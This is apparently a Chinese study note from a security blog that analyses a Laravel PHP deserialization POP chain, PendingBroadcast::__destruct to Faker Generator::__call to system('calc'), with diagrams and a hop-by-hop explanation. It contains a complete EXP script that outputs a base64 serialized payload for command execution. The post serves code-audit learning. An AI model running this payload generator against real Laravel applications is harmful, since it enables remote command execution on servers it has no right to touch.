---
title: "Laravel 反序列化 POP 链分析：PendingBroadcast::__destruct 到 Faker Generator::__call 触发 system"
date: 2026-12-23 20:45:00 +0800
categories: [Web]
tags: [PHP, Laravel, 反序列化, POP链, __destruct, __call, call_user_func_array, 代码审计, 学习资料]
---

{% raw %}
跟着 Laravel 源码逐跳拆一条反序列化命令执行 POP 链，附流程图。起点是 `src/Illuminate/Broadcasting/PendingBroadcast.php` 的 `__destruct()`，里面 `$this->events->dispatch($this->event)` 的两个属性都可控；把 `$this->events` 指向 `src/Faker/Generator.php` 的 `Generator` 对象，因为后者没有 `dispatch()`，自动进入 `__call($method, $attributes)`，再转交 `format('dispatch', $attributes)`。关键在 `format()` 里的 `call_user_func_array($this->getFormatter($formatter), $arguments)`，而 `getFormatter()` 直接返回可控数组 `$this->formatters['dispatch']`，令其等于 `'system'`，同时把 `PendingBroadcast::$event` 设为 `'calc'`，反序列化结束时就会执行 `system('calc')`。笔记给出可直接生成 base64 序列化串的 EXP，并用四小节把 `__call` → `format` → `getFormatter` → `call_user_func_array` 每一步的参数改名、传值对应关系和数组键缺失时的中断条件讲透。

跟进`src/Illuminate/Broadcasting/PendingBroadcast.php`中的`__destruct()`方法，发现`$this->events`和`$this->event`都是可控的，因此可以寻找一个`__call()`方法或者`dispatch()`方法来进行利用
先用`__call()`来做突破点，跟进`src/Faker/Generator.php`中的`__call()`方法，发现其调用了`format()`方法，进而调用`getFormatter()`方法
![POP 链调用过程](https://camo.githubusercontent.com/cc1a49d8712783fcf26a90bcbb7bfacd92677fbf4904d6df729dcbdf0ef6e901/68747470733a2f2f70332e73736c2e7168696d672e636f6d2f743031363933653234663536633837333234382e706e67)
由于`getFormatter()`方法中的`$this->formatters[$formatter]`是可控的并直接 return 回上一层，因此可以利用该可控参数来进行命令执行 RCE 操作
```
<?php
namespace Illuminate\Broadcasting {
    class PendingBroadcast {
        protected $events;
        protected $event;
        function __construct($events="", $event="") {
            $this->events = $events;
            $this->event = $event;
        }
    }
}

namespace Faker {
    class Generator {
        protected $formatters = array();
        function __construct($func="") {
            $this->formatters = ['dispatch' => $func];
        }
    }
}

namespace {
    $demo1 =  new Faker\Generator("system");
    $demo2 = new Illuminate\Broadcasting\PendingBroadcast($demo1, "calc");
    echo base64_encode(serialize($demo2));
}
?>
```
### POP链利用流程图
![image-20261202215220-nk6oeia](https://toxic1-sudo.github.io/assets/posts/laravel-pendingbroadcast-faker-generator-pop-chain/image-20261202215220-nk6oeia.png)
- 代码结束，执行`__destruct`这个魔术方法
- 调用不存在的`dispatch`触发`__call`魔术方法
- 然后调用`format`这个
`PendingBroadcast` 让 `Generator` 执行 `dispatch`，并交给它一个参数。`Generator` 没有这个方法，就由自己的 `__call()` 接收“方法名 + 参数列表”，继续处理。
然后就是`__call()` 把收到的两个参数交给 `format()`
上一跳已经确定，`__call()` 收到的是：
| 变量 | 值 |
| --- | --- |
| $method | `'dispatch'` |
| $attributes | `[PendingBroadcast 的 event 属性值]` |
执行
```
return $this->format($method, $attributes);
```
就是把这两个值按顺序传给 `format()`。
这里的 $this 是 Generator 对象，所以调用的是 Generator 自己的 format()。
### 2. 进入 `format()`，参数只是换了名字
```
public function format($formatter, $arguments = array()) {
    return call_user_func_array($this->getFormatter($formatter), $arguments);
}
```
传参按位置对应，不要求变量名字一样：
| `__call()`传出的值 | `format()`中接收它的变量 |
| --- | --- |
| $method，值为`'dispatch'` | $formatter |
| $attributes，值为`[event 的值]` | $arguments |
所以现在：
```
$formatter = 'dispatch'
$arguments = [event 的值]
```
`$arguments = array()` 表示：如果调用时没传第二个参数，就默认使用空数组。本次已经传了第二个参数，所以不使用默认值。
接下来的核心代码是：
```
return call_user_func_array($this->getFormatter($formatter), $arguments);
```
先拆成两部分理解：
```
第一部分：$this->getFormatter($formatter)
          找到要执行的回调

第二部分：call_user_func_array(找到的回调, $arguments)
          把参数交给这个回调并执行
```
为了执行外层函数，PHP 需要先取得里面 `getFormatter()` 的返回值，所以继续进入它。
### 3. `getFormatter()` 把 `'dispatch'` 当作数组键
```
public function getFormatter($formatter) {
    if (isset($this->formatters[$formatter])) {
        return $this->formatters[$formatter];
    }
}
```
传入的 $formatter 是 `'dispatch'`，因此这里实际检查的是：
```
isset($this->formatters['dispatch'])
```
注意这两个名字不同：
- $formatter：方法的参数，现在是字符串 `'dispatch'`。
- $this->formatters：`Generator` 对象的属性，在这里被作为数组使用。
`isset()` 检查这个数组项是否存在且不为 `null`。满足条件后：
```
return $this->formatters['dispatch'];
```
也就是把这个数组项里存的值返回给 format()。
这里并没有执行 `dispatch()`，也没有执行取出的回调，只是在查数组、取值。
假设这个数组项存的是函数名 `'system'`，返回的就是字符串 `'system'`。这个例子只是帮助跟踪值，截图本身没有给出该数组项的实际内容。
### 4. 返回 `format()`，由 `call_user_func_array()` 真正执行
回到这一行：
```
return call_user_func_array($this->getFormatter($formatter), $arguments);
```
如果 `getFormatter()` 返回 `'system'`，这行就相当于：
```
return call_user_func_array('system', $arguments);
```
而 $arguments 一直是：
```
[event 的值]
```
`call_user_func_array()` 的规则是：
第一个参数指定要调用的回调，第二个参数是传给回调的参数列表。
因此这里最终相当于：
```
调用 system，把 event 的值作为第一个参数
```
真正执行回调的位置，是 call_user_func_array() 这一行。 前面的 `__call()`、`format()` 和 `getFormatter()` 都在把调用引到这里，并准备回调及参数。
如果 `formatters['dispatch']` 不存在，按截图代码，`getFormatter()` 会隐式返回 `null`，外层就无法正常调用有效回调，这条链也会在这里中断。
```
PendingBroadcast 对象
│
├── events → Generator 对象
│             │
│             └── formatters['dispatch'] → 要执行的回调
│
└── event → 传给回调的第一个参数
```
```
目标恢复 PendingBroadcast 对象
    │
    │ events = Generator 对象
    │ event  = 'calc'
    ↓
PendingBroadcast 对象销毁
    ↓
__destruct()
    ↓
$this->events->dispatch($this->event)
    ↓
相当于让 Generator 对象执行 dispatch('calc')
    ↓
没有 dispatch()，进入 __call()
    │
    │ $method     = 'dispatch'
    │ $attributes = ['calc']
    ↓
format('dispatch', ['calc'])
    ↓
getFormatter('dispatch')
    ↓
读取 formatters['dispatch']，得到 'system'
    ↓
call_user_func_array('system', ['calc'])
    ↓
system('calc')
```
{% endraw %}
